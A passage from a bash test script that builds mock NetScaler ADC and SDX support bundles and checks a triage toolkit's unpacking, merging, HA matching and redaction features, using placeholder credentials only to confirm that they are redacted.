    out_37_im=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V37_ADM' && mpsinv --meta" </dev/null 2>&1)

    V37_ADC="$TMP_BASE/101980311/collector_P_10.96.2.10_30Dec2026_12_00"
    mkdir -p "$V37_ADC"/{nsconfig,shell,var/nslog/newnslog}
    cat << 'EOF' > "$V37_ADC/nsconfig/ns.conf"
#NS14.1 Build 73.58
set ns config -IPAddress 10.96.2.10 -netmask 255.255.255.0 -nsvlan 10
add ssl certKey ck_sec -cert a.crt -key a.key -encrypted -passcrypt DEADBEEF999
add authentication tacacsAction tac1 -serverIP 10.96.2.50 -tacacsSecret TAC_SECRET_1 -kcdPassword KCD_PASS_2 -binddnPassword BIND_PASS_3
EOF
    cat << 'EOF' > "$V37_ADC/shell/showcmds.txt"
exec: show interface
Interface 1/1 (10G)
    ENABLED, UP
Interface 1/2 (10G)
    ENABLED, UP
Done
exec: show vlan
VLAN ID: 10
    Interfaces : 1/1
    IPs :
VLAN ID: 20
    Interfaces : 1/2
    IPs :
Done
exec: show ns ip
1) 10.96.2.11 255.255.255.0 SNIP Active NA NA NA Enabled
Done
EOF
    echo "dummy" > "$V37_ADC/var/nslog/newnslog/newnslog.ppe.0"
    echo "not-a-newnslog-archive" | gzip -c > "$V37_ADC/var/nslog/newnslog.1.tar.gz"
    out_37_prf=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V37_ADC' && nsperf" </dev/null 2>&1)
    red37_f="$TMP_BASE/redacted_v37.conf"
    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsredact '$V37_ADC/nsconfig/ns.conf' '$red37_f'" </dev/null >/dev/null 2>&1
    out_37_aud=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V37_ADC' && nsaudit --backup" </dev/null 2>&1)

    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsaccess allow john.doe 24h; nsaccess allow john_doe 24h; nsaccess rm john.doe" </dev/null >/dev/null 2>&1
    out_37_acc=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsaccess status" </dev/null 2>&1)

    RST_BIN="$TMP_BASE/rst_bin"; mkdir -p "$RST_BIN"
    cat << 'EOF' > "$RST_BIN/tshark"
#!/usr/bin/env bash
printf '\t\t2001:db8::1\t2001:db8::2\t443\t54321\t9222\n'
printf '10.1.1.1\t10.1.1.2\t\t\t443\t50001\t9811\n'
printf '10.1.1.1\t10.1.1.2\t\t\t443\t50002\t9811\n'
EOF
    chmod +x "$RST_BIN/tshark"
    touch "$TMP_BASE/mock_v6.cap"
    out_37_rst=$(PATH="$RST_BIN:$PATH" bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsreset -p '$TMP_BASE/mock_v6.cap'" </dev/null 2>&1)
    rst_first_code=$(echo "$out_37_rst" | grep -oE '\[Code [0-9]+' | head -n 1)

    out_37_adm=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsusage admin; type _nsu_admin >/dev/null 2>&1 && echo LEAK_NSU_ADMIN" </dev/null 2>&1)

    if echo "$out_37_mh" | grep -q "Evergreen Asset Delivery DISABLED" && echo "$out_37_fp" | grep -q "B11-ASSET-OFF" && echo "$out_37_tm" | grep -q "\[META\]" && ! echo "$out_37_tm" | grep -q "raw_tail_should_skip_in_meta" && echo "$out_37_im" | grep -q "Signature A (Real VPX OOS)=1" && echo "$out_37_im" | grep -q "action=force_stop" && ! echo "$out_37_im" | grep -q "raw_inv_tail_skip" && echo "$out_37_prf" | grep -q "1 rotation(s) (active: var/nslog/newnslog/newnslog.ppe.0" && ! echo "$out_37_prf" | grep -q "tar\.gz" && ! grep -qE "DEADBEEF999|TAC_SECRET_1|KCD_PASS_2|BIND_PASS_3" "$red37_f" && echo "$out_37_aud" | grep -q "Non-VLAN-1 VLAN 20" && ! echo "$out_37_aud" | grep -q "Non-VLAN-1 VLAN 10" && echo "$out_37_acc" | grep -q "john_doe" && ! echo "$out_37_acc" | grep -q "john\.doe" && echo "$out_37_rst" | grep -q "\[2001:db8::1\]:443 -> \[2001:db8::2\]:54321" && [ "$rst_first_code" = "[Code 9811" ] && echo "$out_37_adm" | grep -q "TOOLKIT ADMIN" && echo "$out_37_adm" | grep -q "nscheck" && echo "$out_37_adm" | grep -q "nsupdate" && echo "$out_37_adm" | grep -q "nsclean" && ! echo "$out_37_adm" | grep -q "LEAK_NSU_ADMIN"; then
        echo "[PASS] [V36-V7-REVIEW-FIXES] Verified B11 assets_package/ui_visible, nsperf archive skip, nsredact secrets, nsaccess literal match, nsreset IPv6+sort, NSVLAN scope, --meta & nsusage admin."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V36-V7-REVIEW-FIXES] One or more v3.6-v7 review fixes or nsusage admin failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 75: v3.6-v8 Phase 1+2 (Bigfoot-aware 2-layer nsunpack/nsextract, half-SDX guard, depth-3 Bigfoot SVM, hosted VPX -abbr tag, shared SDX/ timestamp pairing)
    V38_CASE="$TMP_BASE/101980380"
    V38_STG="$TMP_BASE/v38_stage"
    mkdir -p "$V38_CASE" "$V38_STG/sdx1/SDX/Management_Service_10.200.150.14__31Dec2026_19_24_09"/{var/mps/log,var/mps/mpsdb,var/log,mps}
    mkdir -p "$V38_STG/dom1/bug-report-20261231192411/etc"
    mkdir -p "$V38_STG/vpx1/collector_abbr_S_10.200.150.63_31Dec2026_19_28"/{nsconfig,var/log}
    echo "initsvm ok" > "$V38_STG/sdx1/SDX/Management_Service_10.200.150.14__31Dec2026_19_24_09/var/mps/log/initsvm.log"
    echo "14.1-74.34" > "$V38_STG/sdx1/SDX/Management_Service_10.200.150.14__31Dec2026_19_24_09/mps/version.conf"
    echo "untouched gz" | gzip -c > "$V38_STG/sdx1/SDX/Management_Service_10.200.150.14__31Dec2026_19_24_09/var/log/ns.log.0.gz"
    echo "PRODUCT_VERSION='8.2.0'" > "$V38_STG/dom1/bug-report-20261231192411/etc/sdx-inventory"
    printf "#NS14.1 Build 74.34\nset ns config -IPAddress 10.200.150.63 -netmask 255.255.255.0\n" > "$V38_STG/vpx1/collector_abbr_S_10.200.150.63_31Dec2026_19_28/nsconfig/ns.conf"
    mkdir -p "$V38_STG/outer/SDX"
    tar -czf "$V38_STG/outer/SDX/Management_Service_10.200.150.14__31Dec2026_19_24_09.tar.gz" -C "$V38_STG/sdx1" SDX
    if command -v bzip2 >/dev/null 2>&1; then
        tar -cjf "$V38_STG/outer/SDX/xen_169.254.0.1_31Dec2026_19_24_11.tar.bz2" -C "$V38_STG/dom1" bug-report-20261231192411
    else
        tar -czf "$V38_STG/outer/SDX/xen_169.254.0.1_31Dec2026_19_24_11.tar.gz" -C "$V38_STG/dom1" bug-report-20261231192411
    fi
    tar -czf "$V38_STG/outer/SDX/ns_10.200.150.63_31Dec2026_19_28_35.tgz" -C "$V38_STG/vpx1" collector_abbr_S_10.200.150.63_31Dec2026_19_28
    tar -czf "$V38_CASE/SDX_10.200.150.14_31Dec2026_19_24_09.tar.gz" -C "$V38_STG/outer" SDX

    V38_HALF="$TMP_BASE/101980381/SDX_10.200.150.99_31Dec2026_19_00_00"
    mkdir -p "$V38_HALF/SDX"
    cp "$V38_STG/outer/SDX/Management_Service_10.200.150.14__31Dec2026_19_24_09.tar.gz" "$V38_HALF/SDX/"
    t_half=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; _ns_detect_type '$V38_HALF'" </dev/null 2>/dev/null | tail -n 1)

    out_38_up=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V38_CASE' && nsunpack -a; type _nsu_extract_one >/dev/null 2>&1 && echo LEAK_NSU" </dev/null 2>&1)
    out_38_disc=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; _ns_discover_bundles '$V38_CASE'" </dev/null 2>/dev/null)
    out_38_ctx=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V38_CASE/SDX_10.200.150.14_31Dec2026_19_24_09' && nsctx; cd '$V38_CASE/SDX_10.200.150.14_31Dec2026_19_24_09/SDX/collector_abbr_S_10.200.150.63_31Dec2026_19_28' && nsctx" </dev/null 2>&1)

    V38_BF="$TMP_BASE/101980382/SDX_10.200.150.14_31Dec2026_19_24_09"
    mkdir -p "$V38_BF/SDX/SDX/Management_Service_10.200.150.14__31Dec2026_19_24_09/var/mps/log" "$V38_BF/SDX/bug-report-20261231192411/etc"
    echo "initsvm" > "$V38_BF/SDX/SDX/Management_Service_10.200.150.14__31Dec2026_19_24_09/var/mps/log/initsvm.log"
    echo "PRODUCT_VERSION='8.2.0'" > "$V38_BF/SDX/bug-report-20261231192411/etc/sdx-inventory"
    out_38_bf=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V38_BF' && nsctx" </dev/null 2>&1)

    V38_SH="$TMP_BASE/101980383"
    mkdir -p "$V38_SH/SDX/Management_Service_10.200.150.14__31Dec2026_19_17_16/var/mps/log" "$V38_SH/SDX/Management_Service_10.200.150.16__31Dec2026_19_17_29/var/mps/log"
    mkdir -p "$V38_SH/SDX/bug-report-20261231191718/etc" "$V38_SH/SDX/bug-report-20261231191731/etc"
    echo "initsvm" > "$V38_SH/SDX/Management_Service_10.200.150.14__31Dec2026_19_17_16/var/mps/log/initsvm.log"
    echo "initsvm" > "$V38_SH/SDX/Management_Service_10.200.150.16__31Dec2026_19_17_29/var/mps/log/initsvm.log"
    echo "PRODUCT_VERSION='8.2.0'" > "$V38_SH/SDX/bug-report-20261231191718/etc/sdx-inventory"
    echo "PRODUCT_VERSION='8.2.0'" > "$V38_SH/SDX/bug-report-20261231191731/etc/sdx-inventory"
    out_38_shd=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; _ns_discover_bundles '$V38_SH'" </dev/null 2>/dev/null)
    out_38_sh16=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V38_SH/SDX/Management_Service_10.200.150.16__31Dec2026_19_17_29' && nsctx" </dev/null 2>&1)

    if [ -z "$t_half" ] && [ -f "$V38_CASE/SDX_10.200.150.14_31Dec2026_19_24_09.tar.gz" ] && [ -d "$V38_CASE/SDX_10.200.150.14_31Dec2026_19_24_09/SDX/Management_Service_10.200.150.14__31Dec2026_19_24_09" ] && [ ! -d "$V38_CASE/SDX_10.200.150.14_31Dec2026_19_24_09/SDX/SDX" ] && [ -f "$V38_CASE/SDX_10.200.150.14_31Dec2026_19_24_09/SDX/Management_Service_10.200.150.14__31Dec2026_19_24_09/var/log/ns.log.0.gz" ] && ! echo "$out_38_up" | grep -q "LEAK_NSU" && echo "$out_38_disc" | grep -q "^SDX|$V38_CASE/SDX_10.200.150.14_31Dec2026_19_24_09$" && echo "$out_38_disc" | grep -q "^ADC|.*collector_abbr_S_10.200.150.63" && echo "$out_38_ctx" | grep -q "S-10.200.150.63-31Dec2026_19_28-abbr$" && echo "$out_38_bf" | grep -q "\[SDX SVM Root\].*SDX/SDX/Management_Service_10.200.150.14" && [ "$(echo "$out_38_shd" | grep -c '^SDX|')" -eq 2 ] && echo "$out_38_sh16" | grep -q "\[SDX Dom0 Root\].*bug-report-20261231191731"; then
        echo "[PASS] [V36-V8-NSUNPACK-SDX] nsunpack 2-layer SDX+VPX unwrap, half-SDX guard, Bigfoot depth-3 SVM, -abbr VPX tag & shared SDX/ timestamp pairing verified."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V36-V8-NSUNPACK-SDX] nsunpack 2-layer unwrap or nested/shared SDX discovery failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 76: v3.6-v8 Phase 3 (nsmerge --per-bundle / --group / --single, 11-node <=10 auto-group, exact TOC line jump, revamped nsusage & zero leaks)
    V38_MCASE="$TMP_BASE/101980384"
    V38_MT="$V38_MCASE/101980384_triage"
    mkdir -p "$V38_MT"
    printf "Summary line\n" > "$V38_MT/101980384_00_CASE_SUMMARY.txt"
    printf "Match line\n"   > "$V38_MT/101980384_00_cross_bundle_match.txt"
    for mn in SDX-10.200.150.14-31Dec P-10.200.150.65-31Dec S-10.200.150.66-31Dec S-10.200.150.63-31Dec-abbr; do
        mkdir -p "$V38_MT/$mn"
        echo "Scorecard $mn" > "$V38_MT/$mn/101980384_${mn}_01_nstriage_report.txt"
        echo "Inventory $mn" > "$V38_MT/$mn/101980384_${mn}_03_system_inventory.txt"
    done
    out_m_pb=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsmerge -a '$V38_MT'; type _nsm_pack_files >/dev/null 2>&1 && echo LEAK_NSM" </dev/null 2>&1)
    m_pb_cnt=$(ls -1 "$V38_MT/consolidated"/*.txt 2>/dev/null | wc -l | tr -d ' ')
    m_p2_ln=$(awk '/PART 2:/ {print $2; exit}' "$V38_MT/consolidated/101980384_00_CASE_OVERVIEW.txt" 2>/dev/null)
    m_p2_hdr=$(sed -n "$(( ${m_p2_ln:-0} + 1 ))p" "$V38_MT/consolidated/101980384_00_CASE_OVERVIEW.txt" 2>/dev/null)
    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsmerge -c --group '$V38_MT' >/dev/null" </dev/null 2>&1
    m_grp_cnt=$(ls -1 "$V38_MT/consolidated"/*.txt 2>/dev/null | wc -l | tr -d ' ')
    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsmerge -c --single '$V38_MT' >/dev/null" </dev/null 2>&1
    m_sng_cnt=$(ls -1 "$V38_MT/consolidated"/*.txt 2>/dev/null | wc -l | tr -d ' ')

    V38_BIG="$TMP_BASE/101980385_triage"
    mkdir -p "$V38_BIG"
    echo "sum" > "$V38_BIG/101980385_00_CASE_SUMMARY.txt"
    for k in 1 2 3 4 5 6 7 8 9 10 11; do
        mkdir -p "$V38_BIG/P-10.0.0.$k"
        echo "r$k" > "$V38_BIG/P-10.0.0.$k/01.txt"
    done
    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsmerge -a '$V38_BIG' >/dev/null" </dev/null 2>&1
    m_big_cnt=$(ls -1 "$V38_BIG/consolidated"/*.txt 2>/dev/null | wc -l | tr -d ' ')
    out_u38=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsusage workflow; nsusage merge" </dev/null 2>&1)

    if [ "$m_pb_cnt" = "5" ] && [[ "$m_p2_hdr" == ">>> PART 2:"* ]] && [ "$m_grp_cnt" = "3" ] && [ "$m_sng_cnt" = "1" ] && [ "$m_big_cnt" = "2" ] && ! echo "$out_m_pb" | grep -q "LEAK_NSM" && echo "$out_u38" | grep -q "nsunpack" && echo "$out_u38" | grep -q "nsmerge"; then
        echo "[PASS] [V36-V8-NSMERGE-HELP] nsmerge per-bundle/group/single, 11-node <=10 auto-group, exact TOC offset, revamped nsusage & zero leaks verified."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V36-V8-NSMERGE-HELP] nsmerge consolidation or revamped nsusage failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 77: v3.6-v9 Byte-hygiene nscheck, Smart Layer-1 Console depth-2, Picker parser/classifier, nsnode/nsjump & true HA peer nsmatch
    V39_C1="$TMP_BASE/101980390"
    V39_STG="$TMP_BASE/v39_stg"
    mkdir -p "$V39_C1" "$V39_STG/NetScalerConsole/NetScaler_Console_10.9.9.9.mps/var/mps"
    touch "$V39_STG/NetScalerConsole/NetScaler_Console_10.9.9.9.mps/var/mps/adm_db_schema_dump.sql"
    tar -czf "$V39_C1/NetScaler_Console_wrap.tar.gz" -C "$V39_STG" NetScalerConsole
    out_39_con=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V39_C1' && nsunpack -a >/dev/null && _ns_discover_bundles '$V39_C1'" </dev/null 2>/dev/null)
    out_39_pk=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; _ns_parse_pick '1-3,5,-2' 5 | tr '\n' ','" </dev/null 2>/dev/null)

    V39_HA="$TMP_BASE/101980391"
    mkdir -p "$V39_HA/SDX_10.9.0.14_31Dec2026_19_24_09/SDX/Management_Service_10.9.0.14__31Dec2026_19_24_09"/{var/mps/log,mps}
    echo "initsvm" > "$V39_HA/SDX_10.9.0.14_31Dec2026_19_24_09/SDX/Management_Service_10.9.0.14__31Dec2026_19_24_09/var/mps/log/initsvm.log"
    mkdir -p "$V39_HA/SDX_10.9.0.14_31Dec2026_19_24_09/SDX/collector_abbr_S_10.9.0.63_31Dec2026_19_28/nsconfig"
    mkdir -p "$V39_HA/SDX_10.9.0.14_31Dec2026_19_24_09/SDX/collector_abbr_S_10.9.0.65_31Dec2026_22_28/nsconfig"
    mkdir -p "$V39_HA/support_primary/collector_P_10.9.0.65_31Dec2026_22_43/nsconfig"
    mkdir -p "$V39_HA/support_secondary/collector_S_10.9.0.66_31Dec2026_22_43/nsconfig"
    printf "#NS14.1 Build 74.34\nset ns config -IPAddress 10.9.0.63 -netmask 255.255.255.0\nadd ha node 1 10.9.0.64\nadd server only63 1.1.1.1\n" > "$V39_HA/SDX_10.9.0.14_31Dec2026_19_24_09/SDX/collector_abbr_S_10.9.0.63_31Dec2026_19_28/nsconfig/ns.conf"
    printf "#NS14.1 Build 74.34\nset ns config -IPAddress 10.9.0.65 -netmask 255.255.255.0\nadd ha node 1 10.9.0.66\nadd server stale_abbr 2.2.2.2\n" > "$V39_HA/SDX_10.9.0.14_31Dec2026_19_24_09/SDX/collector_abbr_S_10.9.0.65_31Dec2026_22_28/nsconfig/ns.conf"
    printf "#NS14.1 Build 74.34\nset ns config -IPAddress 10.9.0.65 -netmask 255.255.255.0\nadd ha node 1 10.9.0.66\nadd lb vserver v_sync HTTP 10.9.0.100 80\n" > "$V39_HA/support_primary/collector_P_10.9.0.65_31Dec2026_22_43/nsconfig/ns.conf"
    printf "#NS14.1 Build 74.34\nset ns config -IPAddress 10.9.0.66 -netmask 255.255.255.0\nadd ha node 1 10.9.0.65\nadd lb vserver v_sync HTTP 10.9.0.100 80\n" > "$V39_HA/support_secondary/collector_S_10.9.0.66_31Dec2026_22_43/nsconfig/ns.conf"
    out_39_nm=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V39_HA' && nsmatch | _ns_strip_ansi" </dev/null 2>&1)
    out_39_jn=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V39_HA' && nsnode 2 >/dev/null && pwd" </dev/null 2>/dev/null)

    if echo "$out_39_con" | grep -q "^ADM|$V39_C1/NetScalerConsole/NetScaler_Console_10.9.9.9.mps$" && [ "$out_39_pk" = "0,2,4," ] && echo "$out_39_nm" | grep -Fq "PAIRING TYPE : SDX + Hosted VPX / HA Pair" && echo "$out_39_nm" | grep -Fq "[ABBR-DUP]" && echo "$out_39_nm" | grep -Fq "[HA Config Parity] IN SYNC (0 shared config differences between collector_P_10.9.0.65_31Dec2026_22_43 & collector_S_10.9.0.66_31Dec2026_22_43)" && ! echo "$out_39_nm" | grep -q "10.9.0.63.*10.9.0.65" && [[ "$out_39_jn" == *"/Management_Service_10.9.0.14"* ]]; then
        echo "[PASS] [V36-V9-PICKER-HA-NSNODE] Console Layer-1 depth-2, range/exclusion picker, true HA peer nsmatch (abbr-dup ignored) & nsnode jumper verified."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V36-V9-PICKER-HA-NSNODE] Console Layer-1, range picker, true HA peer nsmatch or nsnode failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 78: v3.6-v9 One-command nsgo (-L -j 2 --slim --redact), 2-level exact TOC, AI Case Manifest & stateful cross-file IP/filename redaction
    V39_GO="$TMP_BASE/101980392"
    V39_GS="$TMP_BASE/v39_gostg"
    mkdir -p "$V39_GO" "$V39_GS/s_old/SDX/Management_Service_10.9.1.14__31Dec2026_19_17_16"/{var/mps/log,mps,shell}
    echo "initsvm" > "$V39_GS/s_old/SDX/Management_Service_10.9.1.14__31Dec2026_19_17_16/var/mps/log/initsvm.log"
    mkdir -p "$V39_GS/o_old/SDX"
    tar -czf "$V39_GS/o_old/SDX/Management_Service_10.9.1.14__31Dec2026_19_17_16.tar.gz" -C "$V39_GS/s_old" SDX
    tar -czf "$V39_GO/SDX_10.9.1.14_31Dec2026_19_17_16.tar.gz" -C "$V39_GS/o_old" SDX

    mkdir -p "$V39_GS/s_new/SDX/Management_Service_10.9.1.14__31Dec2026_19_24_09"/{var/mps/log,mps,shell}
    echo "initsvm" > "$V39_GS/s_new/SDX/Management_Service_10.9.1.14__31Dec2026_19_24_09/var/mps/log/initsvm.log"
    echo "14.1-74.34" > "$V39_GS/s_new/SDX/Management_Service_10.9.1.14__31Dec2026_19_24_09/mps/version.conf"
    mkdir -p "$V39_GS/v63/collector_abbr_S_10.9.1.63_31Dec2026_19_28"/{nsconfig,shell,var/log}
    printf "#NS14.1 Build 74.34\nset ns config -IPAddress 10.9.1.63 -netmask 255.255.255.0\nset system user nsroot -password \"TopSecret999\"\n" > "$V39_GS/v63/collector_abbr_S_10.9.1.63_31Dec2026_19_28/nsconfig/ns.conf"
    mkdir -p "$V39_GS/o_new/SDX"
    tar -czf "$V39_GS/o_new/SDX/Management_Service_10.9.1.14__31Dec2026_19_24_09.tar.gz" -C "$V39_GS/s_new" SDX
    tar -czf "$V39_GS/o_new/SDX/ns_10.9.1.63_31Dec2026_19_28_35.tgz" -C "$V39_GS/v63" collector_abbr_S_10.9.1.63_31Dec2026_19_28
    tar -czf "$V39_GO/SDX_10.9.1.14_31Dec2026_19_24_09.tar.gz" -C "$V39_GS/o_new" SDX

    mkdir -p "$V39_GS/sp/collector_P_10.9.1.65_31Dec2026_22_43"/{nsconfig,shell,var/log}
    printf "#NS14.1 Build 74.34\nset ns config -IPAddress 10.9.1.65 -netmask 255.255.255.0\n" > "$V39_GS/sp/collector_P_10.9.1.65_31Dec2026_22_43/nsconfig/ns.conf"
    tar -czf "$V39_GO/support_primary.tgz" -C "$V39_GS/sp" collector_P_10.9.1.65_31Dec2026_22_43

    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsgo '$V39_GO' --slim --redact >/dev/null" </dev/null 2>&1
    V39_CD="$V39_GO/101980392_triage/consolidated"
    V39_RD="$V39_GO/101980392_triage/consolidated_redacted"
    v39_cc=$(ls -1 "$V39_CD"/*.txt 2>/dev/null | wc -l | tr -d ' ')
    v39_rc=$(ls -1 "$V39_RD"/*.txt 2>/dev/null | wc -l | tr -d ' ')
    v39_pf="$V39_CD/101980392_P-10.9.1.65-31Dec2026_22_43_CONSOLIDATED.txt"
    v39_sln=$(awk '/-> SECTION:/ {print $2; exit}' "$v39_pf" 2>/dev/null)
    v39_shdr=$(sed -n "${v39_sln:-1}p" "$v39_pf" 2>/dev/null)

    if [ ! -d "$V39_GO/SDX_10.9.1.14_31Dec2026_19_17_16" ] && [ "$v39_cc" = "4" ] && [ "$v39_rc" = "4" ] && grep -Fq "AI / GEMINI CASE MANIFEST" "$V39_CD/101980392_00_CASE_OVERVIEW.txt" && [[ "$v39_shdr" == ">>> SECTION:"* ]] && ! grep -rn "10.9.1." "$V39_RD" >/dev/null 2>&1 && ! ls -1 "$V39_RD" | grep -q "10.9.1." && ! grep -rn "TopSecret999" "$V39_RD" >/dev/null 2>&1; then
        echo "[PASS] [V36-V9-NSGO-2LVLTOC-REDACT] nsgo 1-cmd pipeline (-L -j 2 --slim --redact), 2-level exact TOC, AI Case Manifest & stateful batch redaction verified."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V36-V9-NSGO-2LVLTOC-REDACT] nsgo pipeline, 2-level TOC, AI Case Manifest or batch redaction failed!"
        FAIL=$((FAIL + 1))
    fi

    echo -e "\n================================================================================"
    echo "DRY-RUN SUMMARY: PASS=$PASS | FAIL=$FAIL | SKIP=$SKIP"
    echo "================================================================================"
} > "$REPORT_FILE" 2>&1

cat "$REPORT_FILE"
[ "$FAIL" -eq 0 ] && [ "$SKIP" -eq 0 ]
